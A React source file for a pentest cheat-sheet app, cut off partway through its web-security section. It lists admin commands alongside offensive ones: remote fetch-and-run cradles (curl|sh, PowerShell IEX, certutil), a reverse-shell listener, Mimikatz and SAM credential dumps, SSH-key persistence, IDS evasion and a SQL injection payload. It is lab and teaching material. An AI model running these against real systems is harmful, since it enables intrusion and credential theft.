"use client";

import {
  useState,
  useEffect,
  useMemo,
  useRef,
  useCallback,
  type ReactNode,
} from "react";
import {
  SquareTerminal,
  Search,
  Copy,
  Check,
  ScanSearch,
  Plug,
  Zap,
  ShieldAlert,
  Network,
  GraduationCap,
  LayoutGrid,
  Binary,
  Hash as HashIcon,
  X,
  Menu,
  Info,
  ArrowRight,
  AlertTriangle,
  type LucideIcon,
} from "lucide-react";

/* ------------------------------------------------------------------ */
/*  Types                                                              */
/* ------------------------------------------------------------------ */

type CardCategory = "cli" | "nmap" | "ports" | "websec" | "acronyms";
type TabId = "all" | CardCategory | "shell" | "cidr";

interface CheatEntry {
  id: string;
  category: CardCategory;
  title: string;
  command: string;
  description: string;
  tags: string[];
  os?: "Linux" | "Windows" | "Any";
}

/* ------------------------------------------------------------------ */
/*  Data — edit / extend this array to add more entries                */
/* ------------------------------------------------------------------ */

const CHEAT_SHEET_DATA: CheatEntry[] = [
  // ---------------- Linux & Windows CLI ----------------
  
  // ---------------- Linux Fundamentals (1–36) ----------------
  {
    id: "1",
    category: "cli",
    os: "Linux",
    title: "pwd — Print Working Directory",
    command: "pwd",
    description:
      "Prints the full absolute path of the current directory. The fastest way to confirm exactly where you are in the filesystem before running a relative-path command.",
    tags: ["linux", "navigation", "basics"],
  },
  {
    id: "2",
    category: "cli",
    os: "Linux",
    title: "ls — List Directory Contents",
    command: "ls -la",
    description:
      "Lists files and directories. -l gives the long format (permissions, owner, size, modified date); -a includes hidden dotfiles. One of the most-used commands in any Linux session.",
    tags: ["linux", "navigation", "basics"],
  },
  {
    id: "3",
    category: "cli",
    os: "Linux",
    title: "cd — Change Directory",
    command: "cd /var/www\ncd ..\ncd ~",
    description:
      "Moves between directories. '..' goes up one level, '~' jumps to your home directory, and 'cd -' returns to the previous directory you were in.",
    tags: ["linux", "navigation", "basics"],
  },
  {
    id: "4",
    category: "cli",
    os: "Linux",
    title: "mkdir — Make Directory",
    command: "mkdir -p project/src/utils",
    description:
      "Creates a new directory. -p creates any missing parent directories along the path in one shot instead of erroring out.",
    tags: ["linux", "filesystem", "basics"],
  },
  {
    id: "5",
    category: "cli",
    os: "Linux",
    title: "touch — Create Empty File / Update Timestamp",
    command: "touch notes.txt",
    description:
      "Creates an empty file if it doesn't exist, or updates its last-modified timestamp if it does. Quick way to scaffold placeholder files.",
    tags: ["linux", "filesystem", "basics"],
  },
  {
    id: "6",
    category: "cli",
    os: "Linux",
    title: "cp — Copy Files & Directories",
    command: "cp -r source_dir/ backup_dir/",
    description:
      "Copies files or, with -r (recursive), entire directory trees. Add -v for verbose output when copying a lot of files and you want to watch progress.",
    tags: ["linux", "filesystem", "basics"],
  },
  {
    id: "7",
    category: "cli",
    os: "Linux",
    title: "mv — Move / Rename",
    command: "mv old_name.txt new_name.txt",
    description:
      "Moves a file or directory to a new location — and since Linux has no separate 'rename' command, moving a file within the same directory under a new name is how you rename it.",
    tags: ["linux", "filesystem", "basics"],
  },
  {
    id: "8",
    category: "cli",
    os: "Linux",
    title: "rm — Remove Files & Directories",
    command: "rm -rf temp_folder/",
    description:
      "Deletes files. -r removes directories recursively, -f forces deletion without prompting. There's no recycle bin — double-check the path before running with -rf.",
    tags: ["linux", "filesystem", "basics"],
  },
  {
    id: "9",
    category: "cli",
    os: "Linux",
    title: "cat — Concatenate & Display Files",
    command: "cat /etc/hostname",
    description:
      "Prints a file's entire contents to the terminal in one go. Also used to quickly concatenate multiple files together (cat file1 file2 > combined.txt).",
    tags: ["linux", "filesystem", "basics"],
  },
  {
    id: "10",
    category: "cli",
    os: "Linux",
    title: "less — Page Through a File",
    command: "less /var/log/syslog",
    description:
      "Opens a file in a scrollable pager instead of dumping it all to the screen at once — essential for large log files. Use '/searchterm' to search and 'q' to quit.",
    tags: ["linux", "logs", "basics"],
  },
  {
    id: "11",
    category: "cli",
    os: "Linux",
    title: "head — View the Start of a File",
    command: "head -n 20 access.log",
    description:
      "Prints the first N lines of a file (default 10). Handy for peeking at a huge file's structure without opening the whole thing.",
    tags: ["linux", "logs", "basics"],
  },
  {
    id: "12",
    category: "cli",
    os: "Linux",
    title: "tail — View the End of a File",
    command: "tail -f /var/log/auth.log",
    description:
      "Prints the last N lines of a file (default 10). -f 'follows' the file, streaming new lines live as they're written — the standard way to watch a log in real time.",
    tags: ["linux", "logs", "basics"],
  },
  {
    id: "13",
    category: "cli",
    os: "Linux",
    title: "echo — Print Text / Expand Variables",
    command: 'echo "$PATH"',
    description:
      "Prints text or an expanded variable to the terminal. Also commonly used with redirection to write content into a file, e.g. appending a line to a config.",
    tags: ["linux", "shell", "basics"],
  },
  {
    id: "14",
    category: "cli",
    os: "Linux",
    title: "find — Search the Filesystem",
    command: "find /home -name '*.log' -mtime -1",
    description:
      "Recursively searches a directory tree by name, type, size, permissions, or modification time. Here it finds every .log file under /home modified in the last day.",
    tags: ["linux", "filesystem", "enumeration"],
  },
  {
    id: "15",
    category: "cli",
    os: "Linux",
    title: "grep — Search Text with Patterns",
    command: "grep -rn 'ERROR' /var/log/app/",
    description:
      "Searches file contents for a pattern. -r recurses through directories, -n prints matching line numbers. Pair with -E for extended regular expressions.",
    tags: ["linux", "text-processing", "logs"],
  },
  {
    id: "16",
    category: "cli",
    os: "Linux",
    title: "chmod — Change File Permissions",
    command: "chmod 755 deploy.sh",
    description:
      "Sets read/write/execute permissions for owner, group, and others using octal notation (7=rwx, 5=r-x). 755 is the classic 'executable script, readable by everyone' set.",
    tags: ["linux", "permissions", "filesystem"],
  },
  {
    id: "17",
    category: "cli",
    os: "Linux",
    title: "chown — Change File Ownership",
    command: "chown -R www-data:www-data /var/www/html",
    description:
      "Changes the user and group that own a file or directory. -R applies it recursively — common after deploying files as root that a service account needs to own.",
    tags: ["linux", "permissions", "filesystem"],
  },
  {
    id: "18",
    category: "cli",
    os: "Linux",
    title: "sudo — Run as Another User (Superuser)",
    command: "sudo systemctl restart nginx",
    description:
      "Executes a single command with elevated (typically root) privileges, prompting for your own password rather than root's. 'sudo -l' shows exactly what you're permitted to run.",
    tags: ["linux", "permissions", "administration"],
  },
  {
    id: "19",
    category: "cli",
    os: "Linux",
    title: "whoami — Current Username",
    command: "whoami",
    description:
      "Prints the username of the currently logged-in (or currently effective, if you've sudo'd/su'd) user. A one-word sanity check for which account a shell is running as.",
    tags: ["linux", "basics", "enumeration"],
  },
  {
    id: "20",
    category: "cli",
    os: "Linux",
    title: "history — Command History",
    command: "history | grep ssh",
    description:
      "Lists every command previously run in the shell session, numbered. Re-run any entry with '!<number>' instead of retyping it.",
    tags: ["linux", "shell", "basics"],
  },
  {
    id: "21",
    category: "cli",
    os: "Linux",
    title: "man — Manual Pages",
    command: "man tar",
    description:
      "Opens the full reference manual for a command — usage, every flag, and examples. Almost always faster and more complete than a web search for anything already installed on the box.",
    tags: ["linux", "basics", "documentation"],
  },
  {
    id: "22",
    category: "cli",
    os: "Linux",
    title: "ps — Snapshot of Running Processes",
    command: "ps aux",
    description:
      "Lists every running process with its PID, owning user, CPU/memory usage, and full command line. 'aux' shows all processes, for all users, in a user-oriented format.",
    tags: ["linux", "processes", "enumeration"],
  },
  {
    id: "23",
    category: "cli",
    os: "Linux",
    title: "top — Live Process Monitor",
    command: "top",
    description:
      "Opens a live, auto-refreshing view of running processes sorted by resource usage — the go-to first check when a box feels slow. Press 'q' to quit, 'k' to kill a PID.",
    tags: ["linux", "processes", "monitoring"],
  },
  {
    id: "24",
    category: "cli",
    os: "Linux",
    title: "kill — Terminate a Process",
    command: "kill -9 1234",
    description:
      "Sends a signal to a process by PID. -9 (SIGKILL) forces an immediate, un-catchable kill; a plain 'kill' sends SIGTERM first for a graceful shutdown.",
    tags: ["linux", "processes", "administration"],
  },
  {
    id: "25",
    category: "cli",
    os: "Linux",
    title: "df — Disk Free Space",
    command: "df -h",
    description:
      "Shows free and used disk space per mounted filesystem. -h prints sizes in human-readable form — usually the first thing to check when a box says 'no space left on device.'",
    tags: ["linux", "disk", "monitoring"],
  },
  {
    id: "26",
    category: "cli",
    os: "Linux",
    title: "du — Disk Usage",
    command: "du -sh /var/log/*",
    description:
      "Shows how much disk space files/directories are actually consuming. -s summarizes each argument as a single total, -h makes it human-readable — great for hunting down what's filling a partition.",
    tags: ["linux", "disk", "monitoring"],
  },
  {
    id: "27",
    category: "cli",
    os: "Linux",
    title: "free — Memory Usage",
    command: "free -h",
    description:
      "Displays total, used, and available RAM and swap. -h formats the numbers in human-readable units — a quick way to confirm whether a slow box is memory-starved.",
    tags: ["linux", "memory", "monitoring"],
  },
  {
    id: "28",
    category: "cli",
    os: "Linux",
    title: "ip — Network Interfaces & Routing",
    command: "ip a\nip route",
    description:
      "The modern replacement for 'ifconfig'/'route'. 'ip a' lists all interfaces and their addresses; 'ip route' shows the routing table, including the default gateway.",
    tags: ["linux", "networking", "enumeration"],
  },
  {
    id: "29",
    category: "cli",
    os: "Linux",
    title: "ping — Test Host Reachability",
    command: "ping -c 4 8.8.8.8",
    description:
      "Sends ICMP echo requests to check whether a host is reachable and measure round-trip latency. -c 4 limits it to 4 packets instead of running forever.",
    tags: ["linux", "networking", "basics"],
  },
  {
    id: "30",
    category: "cli",
    os: "Linux",
    title: "curl — Transfer Data / Test HTTP Endpoints",
    command: "curl -sI https://example.com",
    description:
      "Sends an HTTP(S) request from the command line. -I fetches headers only, -s silences the progress meter — a fast way to sanity-check an endpoint or redirect chain without a browser.",
    tags: ["linux", "networking", "http"],
  },
  {
    id: "31",
    category: "cli",
    os: "Linux",
    title: "ss — Socket Statistics",
    command: "ss -tulpn",
    description:
      "Lists listening and established sockets with owning process info. The modern, faster replacement for 'netstat' — first stop for checking what's bound to which ports.",
    tags: ["linux", "networking", "enumeration"],
  },
  {
    id: "32",
    category: "cli",
    os: "Linux",
    title: "ssh — Secure Shell Remote Login",
    command: "ssh user@10.10.10.10 -p 22",
    description:
      "Opens an encrypted remote shell session on another machine. Add -i to specify a private key file, or -L/-R to set up port forwarding instead of (or alongside) a login shell.",
    tags: ["linux", "networking", "remote-access"],
  },
  {
    id: "33",
    category: "cli",
    os: "Linux",
    title: "scp — Secure Copy Over SSH",
    command: "scp file.txt user@10.10.10.10:/home/user/",
    description:
      "Copies files to or from a remote machine over an encrypted SSH connection, using the same syntax and auth as ssh. Add -r to copy an entire directory recursively.",
    tags: ["linux", "networking", "file-transfer"],
  },
  {
    id: "34",
    category: "cli",
    os: "Linux",
    title: "tar — Archive & Compress Files",
    command: "tar -czvf backup.tar.gz /var/www/html",
    description:
      "Bundles files into a single archive. -c creates, -z compresses with gzip, -v is verbose, -f names the output file. Use -xzvf to extract a .tar.gz back out.",
    tags: ["linux", "filesystem", "backup"],
  },
  {
    id: "35",
    category: "cli",
    os: "Linux",
    title: "systemctl — Control systemd Services",
    command: "systemctl status nginx\nsystemctl restart nginx",
    description:
      "Manages systemd-controlled services: check status, start/stop/restart, or enable a service to launch automatically on boot. The standard service manager on most modern distros.",
    tags: ["linux", "services", "administration"],
  },
  {
    id: "36",
    category: "cli",
    os: "Linux",
    title: "journalctl — Query systemd Logs",
    command: "journalctl -u nginx -f",
    description:
      "Reads the systemd journal — centralized logs for services and the boot process. -u filters to a specific unit, -f follows new entries live, similar to 'tail -f' but for systemd logs.",
    tags: ["linux", "logs", "administration"],
  },

  // ---------------- Your Custom Commands (37–64) ----------------
  {
    id: "37",
    category: "cli",
    os: "Linux",
    title: "Find SUID Binaries",
    command: "find / -perm -4000 -type f 2>/dev/null",
    description:
      "Recursively searches the filesystem for files with the SUID bit set, silencing permission-denied noise. SUID binaries run with the owner's privileges (often root), making them a classic first stop when hunting for privilege-escalation paths.",
    tags: ["linux", "privesc", "enumeration"],
  },
  {
    id: "38",
    category: "cli",
    os: "Linux",
    title: "Netcat Listener",
    command: "nc -lvnp 4444",
    description:
      "Opens a listener on port 4444. -l listens, -v is verbose, -n skips DNS resolution, and -p sets the local port. This is the standard catcher for an incoming reverse shell.",
    tags: ["linux", "netcat", "listener"],
  },
  {
    id: "39",
    category: "cli",
    os: "Linux",
    title: "SSH Local Port Forward",
    command: "ssh -L 8080:127.0.0.1:80 user@target -N",
    description:
      "Tunnels local port 8080 to port 80 on the target as seen from the target itself. -N means 'no remote command,' just hold the tunnel open. Useful for pivoting into a web app that's only bound to localhost on the far side.",
    tags: ["linux", "ssh", "pivoting", "tunneling"],
  },
  {
    id: "40",
    category: "cli",
    os: "Windows",
    title: "Enumerate Local Users",
    command: "net user",
    description:
      "Lists every local user account on the machine. Follow up with 'net user <name>' for details on a specific account, or 'net localgroup administrators' to see who has admin rights.",
    tags: ["windows", "enumeration", "recon"],
  },
  {
    id: "41",
    category: "cli",
    os: "Linux",
    title: "Check Sudo Permissions",
    command: "sudo -l",
    description:
      "Lists what the current user is allowed to run with sudo, with or without a password. Any binary listed here that can read files, write files, or spawn a shell (check GTFOBins) is an instant privilege-escalation path.",
    tags: ["linux", "privesc", "enumeration", "sudo"],
  },
  {
    id: "42",
    category: "cli",
    os: "Linux",
    title: "Enumerate Cron Jobs",
    command: "cat /etc/crontab; ls -la /etc/cron.*; crontab -l",
    description:
      "Cron jobs that run as root but call a script writable by your current user are a classic privesc path — overwrite the script (or a binary it calls without a full path) and wait for the next run.",
    tags: ["linux", "privesc", "cron", "enumeration"],
  },
  {
    id: "43",
    category: "cli",
    os: "Linux",
    title: "Find World-Writable Files & Dirs",
    command: "find / -writable -type f 2>/dev/null | grep -v '^/proc'",
    description:
      "Surfaces files the current user can modify system-wide. Especially interesting when a world-writable file is owned by root or referenced by a root-run script or service — that's a direct route to privilege escalation.",
    tags: ["linux", "privesc", "enumeration"],
  },
  {
    id: "44",
    category: "cli",
    os: "Linux",
    title: "List Linux Capabilities",
    command: "getcap -r / 2>/dev/null",
    description:
      "Capabilities let a binary do specific root-level things (like cap_setuid) without being full SUID. python3 or perl with cap_setuid+ep set means an instant root shell via the interpreter — always worth checking on top of the SUID search.",
    tags: ["linux", "privesc", "enumeration", "capabilities"],
  },
  {
    id: "45",
    category: "cli",
    os: "Linux",
    title: "Run LinPEAS",
    command:
      "curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh",
    description:
      "Downloads and runs LinPEAS directly in memory, streaming a full automated privilege-escalation enumeration (SUID, capabilities, cron, kernel exploits, credentials, and more) without touching disk.",
    tags: ["linux", "privesc", "enumeration", "automation"],
  },
  {
    id: "46",
    category: "cli",
    os: "Linux",
    title: "Serve Files over HTTP",
    command: "python3 -m http.server 8000",
    description:
      "Spins up a throwaway web server in the current directory, so a target machine can pull tools or exfil data with a single 'wget http://ATTACKER_IP:8000/file'. Zero setup, works anywhere Python3 is installed.",
    tags: ["linux", "file-transfer", "python"],
  },
  {
    id: "47",
    category: "cli",
    os: "Linux",
    title: "Active Listening Ports & Sockets",
    command: "ss -tulpn",
    description:
      "Shows every TCP/UDP socket that's listening, with the owning process ID and name. The modern, faster replacement for 'netstat -tulpn' — useful for spotting internal-only services worth pivoting to.",
    tags: ["linux", "enumeration", "networking"],
  },
  {
    id: "48",
    category: "cli",
    os: "Linux",
    title: "Stabilize a Raw Reverse Shell",
    command:
      "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'\n# then: Ctrl+Z\nstty raw -echo; fg\nexport TERM=xterm",
    description:
      "Upgrades a bare netcat shell into something with tab-completion, arrow keys, Ctrl+C, and a real prompt: spawn a PTY, background it, put your own terminal in raw mode, then foreground it again and set TERM.",
    tags: ["linux", "reverse-shell", "post-exploitation"],
  },
  {
    id: "49",
    category: "cli",
    os: "Linux",
    title: "Recursive Secret Grep",
    command:
      "grep -rEn \"(password|passwd|secret|api_key)\\s*=\" / --include=*.{conf,env,yml,txt} 2>/dev/null",
    description:
      "Hunts config and env files for hard-coded credentials or API keys. Cast a wide net first, then narrow the file types and directories once you know what's on the box — this pattern turns up secrets constantly.",
    tags: ["linux", "enumeration", "credentials"],
  },
  {
    id: "50",
    category: "cli",
    os: "Linux",
    title: "Kernel & OS Fingerprint",
    command: "uname -a; cat /etc/os-release",
    description:
      "Confirms the exact kernel version and distro release, the first thing to check against known local-root kernel exploits (Dirty Pipe, Dirty COW, PwnKit, etc.) before trying anything else.",
    tags: ["linux", "enumeration", "privesc"],
  },
  {
    id: "51",
    category: "cli",
    os: "Linux",
    title: "Read /etc/passwd for User Enumeration",
    command: "cat /etc/passwd",
    description:
      "World-readable by design. Every line is a potential local user; the shell field (/bin/bash vs /usr/sbin/nologin) tells you which ones can actually log in, and UID 0 entries besides root are a red flag worth investigating.",
    tags: ["linux", "enumeration"],
  },
  {
    id: "52",
    category: "cli",
    os: "Linux",
    title: "Generate an SSH Key Pair",
    command: 'ssh-keygen -t ed25519 -f id_ed25519 -N ""',
    description:
      "Creates a passwordless Ed25519 key pair. Drop the .pub into a target's ~/.ssh/authorized_keys for persistence, or generate one for yourself when a box needs a cleaner login than a reverse shell.",
    tags: ["linux", "ssh", "persistence"],
  },
  {
    id: "53",
    category: "cli",
    os: "Linux",
    title: "tmux Detachable Session",
    command: "tmux new -s pentest",
    description:
      "Starts a named tmux session that survives a dropped SSH connection — reattach later with 'tmux attach -t pentest'. Standard practice for long-running scans or shells you don't want to lose.",
    tags: ["linux", "tooling", "workflow"],
  },
  {
    id: "54",
    category: "cli",
    os: "Windows",
    title: "System Information",
    command: "systeminfo",
    description:
      "Dumps OS build, patch level (Hotfix list), architecture, and install date in one shot. Feed the build/hotfix info into Watson or Sherlock to shortlist local privilege-escalation exploits.",
    tags: ["windows", "enumeration", "privesc"],
  },
  {
    id: "55",
    category: "cli",
    os: "Windows",
    title: "Current Privileges",
    command: "whoami /priv",
    description:
      "Lists enabled and disabled privileges for the current token. SeImpersonatePrivilege or SeBackupPrivilege being enabled is a well-known instant-SYSTEM path (e.g. via Potato-family exploits).",
    tags: ["windows", "privesc", "enumeration"],
  },
  {
    id: "56",
    category: "cli",
    os: "Windows",
    title: "Group Memberships",
    command: "whoami /groups",
    description:
      "Shows every group the current user belongs to, including well-known SIDs. Useful for spotting nested admin-group membership or interesting non-default groups a misconfiguration granted access to.",
    tags: ["windows", "enumeration"],
  },
  {
    id: "57",
    category: "cli",
    os: "Windows",
    title: "Active Connections & Owning Process",
    command: "netstat -ano",
    description:
      "Lists every TCP/UDP connection and listening port with its owning PID, so you can cross-reference against 'tasklist' to see exactly which process is bound to what — key for finding internal-only services.",
    tags: ["windows", "enumeration", "networking"],
  },
  {
    id: "58",
    category: "cli",
    os: "Windows",
    title: "Scheduled Tasks Enumeration",
    command: "schtasks /query /fo LIST /v",
    description:
      "Lists every scheduled task with full detail, including the account it runs as and the executable path. A task running as SYSTEM that points to a user-writable path is a direct privilege-escalation route.",
    tags: ["windows", "privesc", "enumeration", "persistence"],
  },
  {
    id: "59",
    category: "cli",
    os: "Windows",
    title: "Download File with PowerShell",
    command:
      "Invoke-WebRequest -Uri http://10.10.10.10/nc.exe -OutFile nc.exe",
    description:
      "Pulls a file over HTTP straight from PowerShell — the modern equivalent of the WebClient download cradle, but writes to disk instead of running in memory. Handy for staging tools you need to keep around.",
    tags: ["windows", "powershell", "file-transfer"],
  },
  {
    id: "60",
    category: "cli",
    os: "Windows",
    title: "certutil Download Trick",
    command:
      "certutil -urlcache -f http://10.10.10.10/payload.exe payload.exe",
    description:
      "Abuses the built-in certutil.exe (meant for certificate management) as a file downloader — a classic living-off-the-land technique for boxes with tight egress or app whitelisting that still allow certutil.",
    tags: ["windows", "file-transfer", "living-off-the-land"],
  },
  {
    id: "61",
    category: "cli",
    os: "Windows",
    title: "Local Administrators Group",
    command: "net localgroup administrators",
    description:
      "Lists every account (local or domain) with local admin rights on the box. If your current low-priv user, or a group it's in, shows up here, you already have the keys — go check.",
    tags: ["windows", "enumeration", "privesc"],
  },
  {
    id: "62",
    category: "cli",
    os: "Windows",
    title: "Dump Credentials with Mimikatz",
    command:
      'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit',
    description:
      "Extracts plaintext passwords, hashes, and Kerberos tickets from LSASS memory for every logged-on user. Requires SYSTEM/admin and gets flagged instantly by any modern AV/EDR — a post-exploitation staple in labs.",
    tags: ["windows", "credentials", "post-exploitation"],
  },
  {
    id: "63",
    category: "cli",
    os: "Linux",
    title: "Find World-Writable Files & Dirs (Alt)",
    command: "find / -writable -type d 2>/dev/null",
    description:
      "Surfaces directories the current user can modify system-wide. Useful for dropping binaries or finding writable script locations.",
    tags: ["linux", "privesc", "enumeration"],
  },
  {
    id: "64",
    category: "cli",
    os: "Linux",
    title: "List Running Processes Detailed",
    command: "ps aux | grep root",
    description:
      "Lists all processes running under the root account to spot vulnerable background daemons.",
    tags: ["linux", "enumeration", "processes"],
  },
  {
    id: "cli-05",
    category: "cli",
    os: "Windows",
    title: "PowerShell Download Cradle",
    command:
      "IEX(New-Object Net.WebClient).DownloadString('http://10.10.10.10/script.ps1')",
    description:
      "Fetches a PowerShell script over HTTP and executes it in memory without writing to disk. Widely used in labs and CTFs to stage payloads; in real environments this pattern is exactly what EDR products fingerprint, so expect it to get flagged.",
    tags: ["windows", "powershell", "living-off-the-land"],
  },
  {
    id: "cli-06",
    category: "cli",
    os: "Windows",
    title: "Dump SAM & SYSTEM Hives",
    command:
      "reg save HKLM\\SAM sam.hive\nreg save HKLM\\SYSTEM system.hive",
    description:
      "Saves the SAM and SYSTEM registry hives to disk for offline extraction of local password hashes (e.g. with secretsdump.py). Requires local admin / SYSTEM to run and is a routine post-exploitation step in authorized assessments.",
    tags: ["windows", "credentials", "post-exploitation"],
  },

  // ---------------- Nmap & Scanning ----------------
  {
    id: "nmap-01",
    category: "nmap",
    title: "Quick TCP SYN Scan",
    command: "nmap -sS -T4 -F 10.10.10.10",
    description:
      "A fast half-open SYN scan (-sS) against the 100 most common ports (-F) at aggressive timing (-T4). Good first pass to see what's alive before a deeper scan.",
    tags: ["nmap", "recon", "tcp"],
  },
  {
    id: "nmap-02",
    category: "nmap",
    title: "Full Service & Version Detection",
    command: "nmap -sC -sV -p- -oN scan.txt 10.10.10.10",
    description:
      "Scans all 65535 TCP ports (-p-), runs default NSE scripts (-sC), fingerprints service versions (-sV), and saves normal output to scan.txt. The thorough, 'run this and go get coffee' scan.",
    tags: ["nmap", "enumeration", "nse"],
  },
  {
    id: "nmap-03",
    category: "nmap",
    title: "UDP Top 100 Ports",
    command: "nmap -sU --top-ports 100 10.10.10.10 -T4",
    description:
      "UDP scans are slow because of rate-limited ICMP responses, so scoping to the top 100 most common UDP ports keeps it practical. Catches services SNMP, DNS, and DHCP miss on a TCP-only scan.",
    tags: ["nmap", "udp", "recon"],
  },
  {
    id: "nmap-04",
    category: "nmap",
    title: "NSE Vulnerability Scripts",
    command: "nmap --script vuln -p 80,443,445 10.10.10.10",
    description:
      "Runs every NSE script tagged 'vuln' against the specified ports, checking for known CVEs and misconfigurations. Noisy and slow, but a fast way to surface low-hanging fruit on in-scope hosts.",
    tags: ["nmap", "nse", "vulnerability-scanning"],
  },
  {
    id: "nmap-05",
    category: "nmap",
    title: "Host Discovery / Ping Sweep",
    command: "nmap -sn 10.10.10.0/24",
    description:
      "Skips port scanning entirely (-sn) and just checks which hosts in the subnet respond, giving you a quick live-host list before you commit time to scanning each one individually.",
    tags: ["nmap", "recon", "discovery"],
  },
  {
    id: "nmap-06",
    category: "nmap",
    title: "Aggressive All-in-One Scan",
    command: "nmap -A -T4 10.10.10.10",
    description:
      "-A bundles OS detection, version detection, script scanning, and traceroute into one run. Convenient for a single target, but loud and slow — save it for after a quick scan has already narrowed things down.",
    tags: ["nmap", "enumeration", "os-detection"],
  },
  {
    id: "nmap-07",
    category: "nmap",
    title: "Scan a Specific Port List",
    command: "nmap -p 21,22,80,443,445,3389 -sV 10.10.10.10",
    description:
      "Targets exactly the ports you care about instead of scanning everything, which is much faster once you already know (or suspect) which services are likely to be open.",
    tags: ["nmap", "recon", "tcp"],
  },
  {
    id: "nmap-08",
    category: "nmap",
    title: "Save Output in All Formats",
    command: "nmap -sC -sV -oA scan_results 10.10.10.10",
    description:
      "-oA writes normal, XML, and grepable output simultaneously with one filename prefix. The XML feeds nicely into report tools; the grepable (.gnmap) is perfect for quick command-line parsing.",
    tags: ["nmap", "reporting", "workflow"],
  },
  {
    id: "nmap-09",
    category: "nmap",
    title: "Firewall / IDS Evasion",
    command: "nmap -f -T2 --data-length 24 10.10.10.10",
    description:
      "-f fragments packets, -T2 slows the scan way down, and padding the data length changes the packet's signature — all aimed at sliding under simple IDS/IPS signature rules. Effectiveness varies a lot by target.",
    tags: ["nmap", "evasion", "stealth"],
  },
  {
    id: "nmap-10",
    category: "nmap",
    title: "Grep Open Ports for Scripting",
    command: "nmap -p- --open -oG - 10.10.10.10 | grep open",
    description:
      "Scans every port, keeps only the ones that are open, and prints grepable output straight to stdout — a common building block for piping target lists into other tools in a one-liner or script.",
    tags: ["nmap", "automation", "workflow"],
  },
  {
    id: "nmap-11",
    category: "nmap",
    title: "Target a Specific NSE Script",
    command: "nmap --script smb-enum-shares -p445 10.10.10.10",
    description:
      "Runs a single named script instead of a whole category — useful once you already know exactly what you're checking for (here, listing SMB shares) rather than the broad, noisy 'vuln' or 'default' sets.",
    tags: ["nmap", "nse", "smb"],
  },
  {
    id: "nmap-12",
    category: "nmap",
    title: "Decoy Scan",
    command: "nmap -D RND:10 10.10.10.10",
    description:
      "Generates 10 random decoy source IPs alongside your real one, so the target's logs show scans from multiple addresses at once, making it harder to tell which one is the actual attacker.",
    tags: ["nmap", "evasion", "stealth"],
  },

  // ---------------- Ports & Protocols ----------------
  {
    id: "port-21",
    category: "ports",
    title: "Port 21 — FTP",
    command: "ftp 10.10.10.10\nnc -nv 10.10.10.10 21",
    description:
      "File Transfer Protocol, cleartext by default. Always test 'anonymous' as both username and password — misconfigured anonymous FTP is still one of the most common easy wins in a network.",
    tags: ["ports", "ftp", "cleartext"],
  },
  {
    id: "port-22",
    category: "ports",
    title: "Port 22 — SSH",
    command: "ssh user@10.10.10.10 -p 22\nssh-audit 10.10.10.10",
    description:
      "Secure Shell for encrypted remote administration. Grab the banner to fingerprint the version, check for weak/legacy algorithms with ssh-audit, and try key-based auth before brute-forcing passwords.",
    tags: ["ports", "ssh", "remote-access"],
  },
  {
    id: "port-8081",
    category: "ports",
    title: "Ports 80 / 443 — HTTP / HTTPS",
    command: "curl -skI https://10.10.10.10\nwhatweb 10.10.10.10",
    description:
      "-I grabs headers only (Server, cookies, redirects); -k ignores self-signed cert errors. whatweb fingerprints the tech stack (CMS, framework, JS libraries) so you know what exploits are even worth trying.",
    tags: ["ports", "http", "https", "web"],
  },
  {
    id: "port-445",
    category: "ports",
    title: "Port 445 — SMB",
    command: "smbclient -L //10.10.10.10 -N\nsmbmap -H 10.10.10.10",
    description:
      "Windows/Samba file sharing. -N attempts a null session with smbclient to list shares without credentials. smbmap then shows read/write permissions per share, which is often where the initial foothold hides.",
    tags: ["ports", "smb", "windows"],
  },
  {
    id: "port-3389",
    category: "ports",
    title: "Port 3389 — RDP",
    command: "xfreerdp /v:10.10.10.10 /u:user /p:pass",
    description:
      "Remote Desktop Protocol. Before connecting, check exposure to BlueKeep-style pre-auth RCEs with an NSE script (rdp-vuln-ms12-020). RDP is also a favorite target for credential-stuffing external footholds.",
    tags: ["ports", "rdp", "windows"],
  },
  {
    id: "port-25",
    category: "ports",
    title: "Port 25 — SMTP",
    command: "nc -nv 10.10.10.10 25\nVRFY root",
    description:
      "Mail transfer protocol. The VRFY (and EXPN) commands, when enabled, let you confirm whether a username exists on the box — a quiet way to build a valid-user list for later password spraying.",
    tags: ["ports", "smtp", "enumeration"],
  },
  {
    id: "port-53",
    category: "ports",
    title: "Port 53 — DNS Zone Transfer",
    command: "dig axfr @10.10.10.10 domain.local",
    description:
      "Attempts a full zone transfer (AXFR) from the target DNS server. If misconfigured to allow transfers from any host, this dumps every record in the zone — subdomains, internal hostnames, the works.",
    tags: ["ports", "dns", "enumeration"],
  },
  {
    id: "port-139",
    category: "ports",
    title: "Port 139 — NetBIOS",
    command: "nbtstat -A 10.10.10.10",
    description:
      "Resolves the NetBIOS name table over the legacy SMB transport, revealing the hostname, domain/workgroup, and whether the box is a domain controller — quick recon before touching port 445 directly.",
    tags: ["ports", "netbios", "smb"],
  },
  {
    id: "port-1433",
    category: "ports",
    title: "Port 1433 — MSSQL",
    command: "mssqlclient.py user@10.10.10.10 -windows-auth",
    description:
      "Connects to a Microsoft SQL Server instance. Once in, xp_cmdshell (if enabled, or re-enablable by a sysadmin-role login) turns a SQL login straight into OS command execution.",
    tags: ["ports", "mssql", "database"],
  },
  {
    id: "port-3306",
    category: "ports",
    title: "Port 3306 — MySQL",
    command: "mysql -h 10.10.10.10 -u root -p",
    description:
      "Connects to a MySQL/MariaDB instance. Always try 'root' with a blank password first — it's a surprisingly common misconfiguration, especially on internal or dev-facing database boxes.",
    tags: ["ports", "mysql", "database"],
  },
  {
    id: "port-6379",
    category: "ports",
    title: "Port 6379 — Redis",
    command: "redis-cli -h 10.10.10.10",
    description:
      "Redis has no authentication by default. An exposed instance can often be abused to write an SSH public key or a cron job to disk, turning simple key-value access into full remote code execution.",
    tags: ["ports", "redis", "database"],
  },
  {
    id: "port-5985",
    category: "ports",
    title: "Port 5985 — WinRM",
    command: "evil-winrm -i 10.10.10.10 -u user -p 'Password123'",
    description:
      "Windows Remote Management, the modern successor to remote PowerShell over RDP. evil-winrm drops you into an interactive PowerShell session and makes uploading/downloading files trivial once you have valid creds.",
    tags: ["ports", "winrm", "windows"],
  },

  // ---------------- Web Sec & OWASP ----------------
  {
    id: "web-01",
    category: "websec",
    title: "SQL Injection — UNION-based",
    command: "' UNION SELECT NULL,NULL,version()-- -",
    description:
